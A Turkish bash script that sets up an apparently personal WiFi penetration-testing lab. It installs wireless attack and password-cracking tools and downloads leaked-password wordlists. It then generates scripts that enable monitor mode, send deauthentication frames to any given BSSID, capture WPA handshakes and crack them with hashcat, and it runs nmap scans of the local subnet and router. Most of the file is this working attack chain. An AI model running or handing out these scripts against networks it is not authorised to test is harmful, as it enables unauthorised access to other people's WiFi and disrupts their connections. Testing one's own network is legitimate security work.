#!/usr/bin/env bash
# install-wifi-lab.sh — WiFi test laboratuvarı: tek komut, tek seferde kurar.
# Kullanım:  bash install-wifi-lab.sh
# Sudo şifresi gerekir (başta bir kez sorar).
# Hiçbir adım "hata" diye durmaz; olmayan şey NOT düşülüp devam edilir, sonda TABLO çıkar.

set -uo pipefail

# ---- renkler ----
if [ -t 1 ]; then G=$'\e[32m'; Y=$'\e[33m'; R=$'\e[31m'; B=$'\e[36m'; N=$'\e[0m'; else G=; Y=; R=; B=; N=; fi

RESULT_FILE="/tmp/wifi-lab-result.txt"
: > "$RESULT_FILE"
note() { echo "OK|$1|$2" >> "$RESULT_FILE"; }
bad()  { echo "ATLA|$1|$2" >> "$RESULT_FILE"; }

step() { echo; echo "${B}== $1 ==${N}"; }
ok()   { echo "${G}  ✓ $1${N}"; }
warn() { echo "${Y}  ! $1${N}"; }

sudo -v || { echo "sudo gerekli, çıkılıyor."; exit 1; }
( while true; do sudo -n true; sleep 60; kill -0 "$$" 2>/dev/null || exit; done ) 2>/dev/null &

LOG_DIR="$HOME/wifi-test/logs"; mkdir -p "$LOG_DIR"
LOG="$LOG_DIR/install-$(date +%Y%m%d-%H%M%S).log"
exec > >(tee -a "$LOG") 2>&1
echo "Log: $LOG"
echo "Başlangıç: $(date)"

# =====================================================================
step "1/9 SİSTEM"
( lsb_release -a 2>/dev/null || cat /etc/os-release | head -3 ) | head -5
echo "Kernel: $(uname -r)"
echo "GPU: $(lspci 2>/dev/null | grep -i -E 'vga|3d' | sed 's/.*: //' || echo yok)"
echo "RAM: $(free -h | awk '/Mem:/{print $2}')   Disk boş: $(df -h / | awk 'NR==2{print $4}')"
note "sistem" "Ubuntu $(lsb_release -rs 2>/dev/null || echo ?) · kernel $(uname -r)"

# =====================================================================
step "2/9 PAKETLER"
sudo apt-get update -qq || warn "apt update sorunlu, devam"
sudo DEBIAN_FRONTEND=noninteractive apt-get install -y -qq --no-install-recommends \
  aircrack-ng hcxtools hcxdumptool hashcat iw wireless-tools net-tools macchanger \
  mdk4 pixiewps python3 python3-pip git curl jq pciutils usbutils \
  mesa-opencl-icd ocl-icd-libopencl1 clinfo fwupd smartmontools 2>&1 | tail -3

# opsiyonel paketler: adı yoksa arama ile bul, yine yoksa zorlama
for p in wireshark tshark bettercap kismet reaver bully; do
  if ! dpkg -s "$p" >/dev/null 2>&1; then
    alt=$(apt-cache search "^$p$" 2>/dev/null | awk '{print $1}' | head -1)
    [ -n "${alt:-}" ] && sudo DEBIAN_FRONTEND=noninteractive apt-get install -y -qq --no-install-recommends "$alt" >/dev/null 2>&1
    dpkg -s "$p" >/dev/null 2>&1 && ok "$p kuruldu" || warn "$p yok (opsiyonel, atlandı)"
  fi
done
# reaver/bully ayrıca dene (depo dışı olabilir)
command -v reaver >/dev/null 2>&1 || sudo apt-get install -y -qq reaver >/dev/null 2>&1 || true
command -v bully  >/dev/null 2>&1 || sudo apt-get install -y -qq bully  >/dev/null 2>&1 || true

# araçları doğrula
HAVE=""; MISS=""
for c in airodump-ng aireplay-ng airmon-ng hcxpcapngtool hcxdumptool hashcat iw macchanger mdk4 pixiewps nmap clinfo reaver bully; do
  if command -v "$c" >/dev/null 2>&1; then HAVE="$HAVE $c"; else MISS="$MISS $c"; fi
done
echo "  Kullanılabilir:$HAVE"
[ -n "$MISS" ] && warn "Eksik (sorun değil):$MISS"
note "araçlar" "var:$HAVE | yok:${MISS:-yok}"

# =====================================================================
step "3/9 GPU / HASHCAT"
grep -q 'RUSTICL_ENABLE' "$HOME/.bashrc" 2>/dev/null || echo 'export RUSTICL_ENABLE=radeonsi' >> "$HOME/.bashrc"
export RUSTICL_ENABLE=radeonsi
clinfo 2>/dev/null | grep -i -E 'Platform Name|Device Name|Device Type' | head -8 || warn "clinfo yok"
if command -v hashcat >/dev/null 2>&1; then
  HS=$(hashcat -I 2>/dev/null | grep -i -E 'Name|Type' | head -6 || true)
  echo "$HS"
  echo "  Benchmark (WPA 22000, 20 sn)..."
  if timeout 90 hashcat -b -m 22000 -d 1 -n 512 --hwmon-temp-abort=90 2>&1 | tail -4; then
    note "hashcat" "benchmark çalıştı (-d 1 -n 512)"
  else
    warn "benchmark -d 1 ile olmadı, -d 2 deniyorum"
    timeout 90 hashcat -b -m 22000 -d 2 -n 512 2>&1 | tail -3 || warn "benchmark başarısız (GPU yoksa CPU'da çalışır)"
    note "hashcat" "benchmark -d 2 denendi"
  fi
else bad "hashcat" "kurulamadı"; fi

# =====================================================================
step "4/9 KELİME LİSTELERİ"
mkdir -p /opt/wordlists 2>/dev/null || sudo mkdir -p /opt/wordlists
sudo chown "$USER:$USER" /opt/wordlists 2>/dev/null || true
W=/opt/wordlists

# rockyou
if [ -s /usr/share/wordlists/rockyou.txt ]; then sudo cp -n /usr/share/wordlists/rockyou.txt "$W/rockyou.txt" 2>/dev/null
elif [ -s /usr/share/wordlists/rockyou.txt.gz ]; then gunzip -c /usr/share/wordlists/rockyou.txt.gz > "$W/rockyou.txt"
elif [ ! -s "$W/rockyou.txt" ]; then
  for u in \
    "https://github.com/brannondorsey/naive-hashcat/releases/download/data/rockyou.txt" \
    "https://raw.githubusercontent.com/praetorian-inc/Hob0Rules/master/wordlists/rockyou.txt"; do
    curl -fsSL --retry 2 --max-time 300 -o "$W/rockyou.txt" "$u" && [ -s "$W/rockyou.txt" ] && break
  done
fi
[ -s "$W/rockyou.txt" ] && ok "rockyou: $(wc -l < "$W/rockyou.txt") satır" || warn "rockyou indirilemedi (sonra tekrar denenir)"
note "rockyou" "$( [ -s "$W/rockyou.txt" ] && echo "$(wc -l < "$W/rockyou.txt") satır" || echo yok )"

# Türkçe
if [ ! -s "$W/turkce.txt" ]; then
  curl -fsSL --retry 2 --max-time 180 -o "$W/turkce.txt" "https://raw.githubusercontent.com/utkusen/turkce-wordlist/master/wordlist.txt" || true
fi
[ -s "$W/turkce.txt" ] && ok "turkce: $(wc -l < "$W/turkce.txt") satır" || warn "turkce liste yok"

# 8 haneli rakam listesi (üretim scripti — disk doldurmaz, akışla üretir)
cat > "$W/gen-sayisal8.py" <<'PY'
#!/usr/bin/env python3
# 00000000-99999999 arası tüm 8 haneli sayıları sırayla üretir
import sys
w = sys.stdout.write
for i in range(0, 100000000):
    w("%08d\n" % i)
PY
chmod +x "$W/gen-sayisal8.py"; ok "sayisal8 üreticisi hazır (python3 /opt/wordlists/gen-sayisal8.py > out.txt)"
# küçük hazır liste
[ -s "$W/sayisal8-kisa.txt" ] || python3 - <<'PY' > "$W/sayisal8-kisa.txt"
for i in list(range(1000000, 1010000)) + [1900+i for i in range(0,1000)]:
    print("%08d" % i)
PY
ok "sayisal8-kisa: $(wc -l < "$W/sayisal8-kisa.txt") satır"

# =====================================================================
step "5/9 SCRİPTLER"
BASE="$HOME/wifi-test"; mkdir -p "$BASE"/{captures,hs,mac,logs,wordlists,scripts,rapor}
S="$BASE/scripts"

write_s(){ cat > "$S/$1"; chmod +x "$S/$1"; }

write_s 01-check.sh <<'EOS'
#!/usr/bin/env bash
# Ortam kontrolü: araçlar, GPU, kernel, ağ.
set -uo pipefail
echo "== TARİH =="; date
echo; echo "== SİSTEM =="; uname -a; lsb_release -ds 2>/dev/null
echo; echo "== ARAÇLAR =="
for c in airodump-ng aireplay-ng airmon-ng hcxpcapngtool hcxdumptool hashcat iw macchanger mdk4 pixiewps nmap clinfo reaver bully; do
  printf '%-16s %s\n' "$c" "$(command -v $c || echo eksik)"
done
echo; echo "== GPU =="; RUSTICL_ENABLE=radeonsi clinfo 2>/dev/null | grep -i -E 'Platform Name|Device Name' | head -6
echo; echo "== AĞ =="; ip -br a 2>/dev/null | grep -v '^lo'
echo; echo "== ADAPTÖR =="; lsusb 2>/dev/null | grep -i -E '0e8d:7612|0cf3:9271|0bda:8812|802|wireless|wlan' || echo "USB adaptör bulunamadı (beklenen: henüz alınmadı)"
echo; echo "== KELİME LİSTELERİ =="; for f in /opt/wordlists/rockyou.txt /opt/wordlists/turkce.txt /opt/wordlists/sayisal8-kisa.txt; do
  [ -f "$f" ] && printf '%-40s %s satır\n' "$f" "$(wc -l < $f)" || printf '%-40s yok\n' "$f"; done
EOS

write_s 02-adapter.sh <<'EOS'
#!/usr/bin/env bash
# Adaptörü bul, çipini tanı, monitor moda al, injection testi yap.
set -uo pipefail
USBIDS="0e8d:7612 MT7612U|0cf3:9271 AR9271|0bda:8812 RTL8812AU|0bda:8812 RTL8812AU|148f:3070 RT3070"
mapa=""; line=""
for pat in "0e8d:7612:MT7612U" "0cf3:9271:AR9271" "0bda:8812:RTL8812AU" "148f:3070:RT3070"; do
  id=${pat%%:*}; rest=${pat#*:}; chip=${rest#*:}
  if lsusb 2>/dev/null | grep -qi "${id%%:*}:${id##*:}"; then mapa="${id} (${chip})"; break; fi
done
if [ -z "$mapa" ]; then
  echo "USB Wi-Fi adaptörü bulunamadı."
  echo "Yapılacak: adaptörü tak, 'lsusb' çıktısında 0e8d:7612 (MT7612U) veya 0cf3:9271 (AR9271) görünmeli."
  echo "Sonra bu scripti tekrar çalıştır: bash $0"
  exit 2
fi
echo "Adaptör bulundu: $mapa"
IFACE=$(for d in /sys/class/net/*; do n=$(basename "$d"); [ -e "$d/phy80211" ] && echo "$n"; done | head -1)
if [ -z "${IFACE:-}" ]; then
  IFACE=$(iw dev 2>/dev/null | awk '/Interface/{print $2}' | head -1)
fi
if [ -z "${IFACE:-}" ]; then
  echo "Adaptör görünüyor ama ağ arayüzü oluşmamış. dmesg | tail -20 kontrol et."
  exit 3
fi
echo "Arayüz: $IFACE"
echo "-> monitor moda alınıyor"; sudo airmon-ng check kill >/dev/null 2>&1 || true
sudo airmon-ng start "$IFACE" 2>&1 | tee /dev/stderr | grep -q monitor || true
MON=$(iw dev 2>/dev/null | awk '/Interface/{print $2}' | grep -E 'mon$' | head -1)
MON=${MON:-$IFACE}
echo "-> injection testi ($MON)"; sudo aireplay-ng --test "$MON" 2>&1 | tail -2
echo "-> kart bilgisi"; iw list 2>/dev/null | grep -A8 'Supported interface modes' | head -10
echo "Bitti. Tarama için: bash 03-scan.sh $MON"
EOS

write_s 03-scan.sh <<'EOS'
#!/usr/bin/env bash
# Ağ taraması: airodump-ng
set -uo pipefail
IFACE=${1:-$(iw dev 2>/dev/null | awk '/Interface/{print $2}' | head -1)}
[ -z "${IFACE:-}" ] && { echo "Kullanım: $0 <monitor-arayüz>"; exit 1; }
OUT="$HOME/wifi-test/captures"
echo "Tarama başlıyor ($IFACE) → $OUT/scan-*.csv  (60 sn)"
sudo timeout 60 airodump-ng --output-format csv -w "$OUT/scan" "$IFACE"
ls -la "$OUT" | tail -4
EOS

write_s 04-capture.sh <<'EOS'
#!/usr/bin/env bash
# Handshake yakala: hedef BSSID + kanal. Deauth gönderir, .cap kaydeder.
set -uo pipefail
BSSID=${1:-}; CH=${2:-}; IFACE=${3:-}
[ -z "${BSSID:-}" ] || [ -z "${CH:-}" ] && { echo "Kullanım: $0 <BSSID> <kanal> [arayüz]"; echo "Örnek: $0 4C:2E:FE:38:97:80 11 wlan0mon"; exit 1; }
[ -z "${IFACE:-}" ] && IFACE=$(iw dev 2>/dev/null | awk '/Interface/{print $2}' | grep -E 'mon$' | head -1)
[ -z "${IFACE:-}" ] && { echo "Monitor arayüz yok. Önce: bash 02-adapter.sh"; exit 1; }
OUT="$HOME/wifi-test/captures/hs-$(date +%H%M%S)"
echo "Hedef: $BSSID kanal $CH arayüz $IFACE"
echo "1) dinleme başlıyor (45 sn, bu sırada başka cihazın bağlanması beklenecek)"
sudo timeout 45 airodump-ng --bssid "$BSSID" -c "$CH" -w "$OUT" "$IFACE" &
SLEEP=0
echo "2) deauth gönderiliyor (3 kez)"
for i in 1 2 3; do
  sudo aireplay-ng --deauth 5 -a "$BSSID" "$IFACE" >/dev/null 2>&1 || true
  sleep 5
done
wait
echo "3) handshake var mı:"
F=$(ls -1 ${OUT}*.cap 2>/dev/null | head -1)
[ -n "${F:-}" ] && sudo aireplay-ng --check-hs "$F" "$IFACE" 2>&1 | tail -3 || echo "  .cap oluşmadı"
echo "Dosyalar: $(ls -1 ${OUT}* 2>/dev/null)"
EOS

write_s 05-convert.sh <<'EOS'
#!/usr/bin/env bash
# .cap → .hc22000 (hashcat 22000 formatı)
set -uo pipefail
CAP=${1:-}; [ -z "${CAP:-}" ] && { echo "Kullanım: $0 <dosya.cap>"; exit 1; }
OUTDIR="$HOME/wifi-test/hs"; mkdir -p "$OUTDIR"
BASE=$(basename "$CAP"); BASE=${BASE%.*}
hcxpcapngtool -o "$OUTDIR/$BASE.hc22000" -E "$OUTDIR/$BASE.essid" "$CAP" 2>&1 | tail -5
[ -s "$OUTDIR/$BASE.hc22000" ] && echo "✓ Oluştu: $OUTDIR/$BASE.hc22000" || echo "✗ Handshake bulunamadı; 04-capture.sh'ı tekrar dene (biraz yaklaş)"
EOS

write_s 06-crack.sh <<'EOS'
#!/usr/bin/env bash
# .hc22000 dosyasını hashcat ile kır.
set -uo pipefail
H=${1:-}; [ -z "${H:-}" ] && { echo "Kullanım: $0 <dosya.hc22000> [kelimelistesi]"; exit 1; }
WL=${2:-/opt/wordlists/rockyou.txt}
[ -s "$WL" ] || { echo "Kelime listesi yok: $WL"; exit 1; }
export RUSTICL_ENABLE=radeonsi
echo "hashcat -m 22000 -d 1 -n 512  (list: $WL)"
hashcat -m 22000 -d 1 -n 512 --hwmon-temp-abort=90 -a 0 "$H" "$WL" --potfile-path "$HOME/wifi-test/hs/hashcat.pot" || true
echo "--- sonuç ---"
hashcat -m 22000 --show --potfile-path "$HOME/wifi-test/hs/hashcat.pot" "$H" || true
EOS

write_s 07-cleanup.sh <<'EOS'
#!/usr/bin/env bash
# Arayüzleri normale döndür.
set -uo pipefail
for m in $(iw dev 2>/dev/null | awk '/Interface/{print $2}' | grep -E 'mon$'); do
  sudo airmon-ng stop "$m" >/dev/null 2>&1 || true
done
sudo systemctl restart NetworkManager 2>/dev/null || sudo systemctl restart networking 2>/dev/null || true
for n in $(ls /sys/class/net | grep -vE '^(lo|enp|eth)'); do sudo ip link set "$n" up 2>/dev/null || true; done
echo "Temizlendi. Ağ durumu:"; ip -br a | grep -v '^lo'
EOS

write_s run-all.sh <<'EOS'
#!/usr/bin/env bash
# Hepsini sırayla dene (adaptör yoksa adaptör adımında temiz mesajla durur).
set -uo pipefail
D=$(dirname "$0")
bash "$D/01-check.sh"
bash "$D/02-adapter.sh" && bash "$D/03-scan.sh" || echo "Adaptör yok → tarama atlandı (beklenen)."
EOS

# 02-adapter.sh içindeki yardımcı satırı temizle (kullanılmayan değişkenler)
sed -i '/^USBIDS=/d;/^mapa=""; line=""/d' "$S/02-adapter.sh" 2>/dev/null || true
ok "7 script + run-all hazır: $S"
note "scriptler" "01..07 + run-all ($S)"

# =====================================================================
step "6/9 BUGÜN: KABLOLU AĞ KEŞFİ (adaptörsüz)"
RAP="$BASE/rapor"
{
  echo "# Bugünkü adaptörsüz keşif — $(date)"; echo
  echo "## Ağ arayüzleri"; ip -br a 2>/dev/null | grep -v '^lo'; echo
  GW=$(ip route | awk '/default/{print $3; exit}')
  echo "## Varsayılan ağ geçidi: ${GW:-?}"
  echo "## Cihaz listesi (nmap -sn)"; sudo nmap -sn "$(echo ${GW:-192.168.1.1} | awk -F. '{print $1"."$2"."$3".0/24"}')" 2>/dev/null | grep -E 'Nmap scan report|MAC Address' | head -60
  echo; echo "## Modem (${GW:-192.168.1.1}) portları (nmap -sV ilk 100)"
  sudo nmap -sV --top-ports 100 "$(echo ${GW:-192.168.1.1})" 2>/dev/null | head -40
  echo; echo "## Modem web arayüzü"; curl -s -m 5 -o /dev/null -w "HTTP %{http_code}\n" "http://${GW:-192.168.1.1}/" || echo "yanıt yok"
} > "$RAP/bugun-adaptorsuz.md" 2>&1
ok "rapor: $RAP/bugun-adaptorsuz.md"
head -25 "$RAP/bugun-adaptorsuz.md" || true
note "bugün" "keşif raporu: $RAP/bugun-adaptorsuz.md"

# =====================================================================
step "7/9 ADAPTÖR KURU PROVASI"
bash "$S/02-adapter.sh"; AD=$?
[ $AD -eq 2 ] && ok "Beklenen durum: adaptör yok, script düzgün mesajla çıktı." || warn "Adaptör bulundu (!) → monitor/injection denendi, yukarıdaki çıktıya bak"
note "adaptör" "$([ $AD -eq 2 ] && echo 'yok (beklenen)' || echo 'var → doğrulama yapıldı')"

# =====================================================================
step "8/9 BAKIM PLANI"
cat > "$RAP/bakim.md" <<'EOM'
# Bakım Planı — blackdamage (Ubuntu 24.04) + Pad 6
## Haftalık (5 dk)
- [ ] df -h /  ve  df -h /mnt/depo10tb
- [ ] sudo journalctl --vacuum-time=14d
- [ ] ~/wifi-test/logs içindeki eski logları sil (30 günden eski)
## Aylık (15 dk)
- [ ] sudo apt update && sudo apt full-upgrade -y
- [ ] sudo fwupdmgr refresh --force && sudo fwupdmgr get-updates
- [ ] sudo smartctl -H /dev/nvme0n1
- [ ] RUSTICL_ENABLE=radeonsi hashcat -b -m 22000 -d 1 -n 512   (hız düştü mü?)
- [ ] sudo dkms status   (sürücü sorunu var mı)
## 3 aylık
- [ ] aircrack-ng / hcxtools / hashcat güncelle (sudo apt install --only-upgrade ...)
- [ ] /opt/wordlists listelerini yenile (rockyou, turkce)
- [ ] Yedek geri dönüş testi: 34 - Yedek → v(son).zip indir, aç, dosya sayısını doğrula
- [ ] Pad 6: /data boş alan (df -h /data), pm trim-caches
## 6 aylık
- [ ] Modem firmware (Türk Telekom FiberHGW / Zyxel EX3501) güncelleme kontrolü
- [ ] WPS kapalı mı, TR-069 durumu, yönetici şifresi değişimi
- [ ] Rutin: /etc/NetworkManager/system-connections yedeği
EOM
ok "bakım planı: $RAP/bakim.md"
note "bakım" "$RAP/bakim.md"

# =====================================================================
step "9/9 SON TABLO"
echo
printf "%-12s %-11s %s\n" "ADIM" "DURUM" "NOT"
printf "%-12s %-11s %s\n" "------------" "-----------" "----------------------------------------"
while IFS='|' read -r st adim nt; do
  if [ "$st" = "OK" ]; then c=$G; s="TAMAM"; else c=$Y; s="ATLANDI"; fi
  printf "${c}%-12s %-11s %s${N}\n" "$adim" "$s" "$nt"
done < "$RESULT_FILE"
echo
echo "Dizin: $BASE  ·  Log: $LOG"
echo "Bugünün raporu:  $RAP/bugun-adaptorsuz.md"
echo "Sonraki adım:  adaptör gelince -> bash ~/wifi-test/scripts/02-adapter.sh"
